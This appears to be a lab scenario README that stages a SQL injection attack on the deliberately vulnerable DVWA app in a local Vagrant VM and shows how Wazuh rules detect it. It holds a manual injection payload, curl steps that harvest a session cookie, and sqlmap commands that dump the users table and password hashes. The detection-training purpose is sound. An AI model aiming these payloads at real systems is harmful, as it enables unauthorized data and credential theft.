# Scenario 02: SQL Injection against DVWA

**MITRE ATT&CK technique:** T1190 - Exploit Public-Facing Application
**Target:** DVWA (Damn Vulnerable Web App), security level: low
**Difficulty:** beginner/intermediate

## Setup

```bash
cd scenarios/02-dvwa-sqli
vagrant up
ansible-playbook -i inventory.ini ../../ansible/wazuh-agent.yml \
  -e wazuh_manager_ip=192.168.56.5
```

Visit `http://192.168.56.21` in Kali's browser, log in
(`admin` / `password` - DVWA's documented default), set security level to
**low** under DVWA Security, then go to the SQL Injection module.

## Attack walkthrough (from Kali)

1. **Manual confirmation** - in the SQLi input field, try:
   ```
   1' OR '1'='1
   ```
   If the page returns all user records instead of one, the injection
   point is confirmed.

2. **Automate extraction with sqlmap**, pointing at the vulnerable
   parameter. Extract your `PHPSESSID` directly in Kali (or copy it from
   browser DevTools → Application/Storage → Cookies):
   ```bash
   TOKEN=$(curl -s -c /tmp/dvwa.cookies http://192.168.56.21/login.php | grep -oP "user_token' value='\K[^']+")
   curl -s -b /tmp/dvwa.cookies -c /tmp/dvwa.cookies -L -d "username=admin&password=password&Login=Login&user_token=${TOKEN}" http://192.168.56.21/login.php > /dev/null
   PHPSESSID=$(grep PHPSESSID /tmp/dvwa.cookies | awk '{print $7}')
   echo "PHPSESSID=$PHPSESSID"

   sqlmap -u "http://192.168.56.21/vulnerabilities/sqli/?id=1&Submit=Submit#" \
     --cookie="PHPSESSID=${PHPSESSID}; security=low" \
     --batch --dbs
   ```
   **Expected output:**
   ```text
   available databases [2]:
   [*] dvwa
   [*] information_schema
   ```

3. **Dump a table** once you've identified the database:
   ```bash
   sqlmap -u "http://192.168.56.21/vulnerabilities/sqli/?id=1&Submit=Submit#" \
     --cookie="PHPSESSID=${PHPSESSID}; security=low" \
     --batch -D dvwa -T users --dump
   ```
   **Expected output:**
   5 rows dumped from `dvwa.users` (`admin`, `gordonb`, `1337`, `pablo`, `smithy`) with cracked MD5 passwords.

## What Wazuh should show

- `Vagrantfile` mounts DVWA's container Apache logs to `/var/log/dvwa-apache`
  on `dvwa-host`. Add that file as a `<localfile>` source in
  `/var/ossec/etc/ossec.conf` on `dvwa-host` and restart `wazuh-agent`:
  ```xml
  <localfile>
    <log_format>apache</log_format>
    <location>/var/log/dvwa-apache/access.log</location>
  </localfile>
  ```
- Wazuh's built-in web attack rule **31103** (`SQL injection attempt.`,
  level 7, `sql_injection` / `web,accesslog,attack` groups, MITRE `T1190`)
  fires when `sqlmap` or manual SQLi payloads hit the access log.
- To escalate successful (`HTTP 200`) or automated burst SQLi to **High
  severity (level 12+)**, install `wazuh-rules/sqli-high-severity.xml`
  (rules **100300** level 12 and **100301** level 13) on `wazuh-manager`.
- If nothing fires: this usually means the access log isn't being
  shipped yet, not that the attack failed - check `ossec.conf` on the
  target first. This is a common and useful early lesson in log source
  coverage gaps.

## Cleanup

```bash
vagrant destroy -f
```
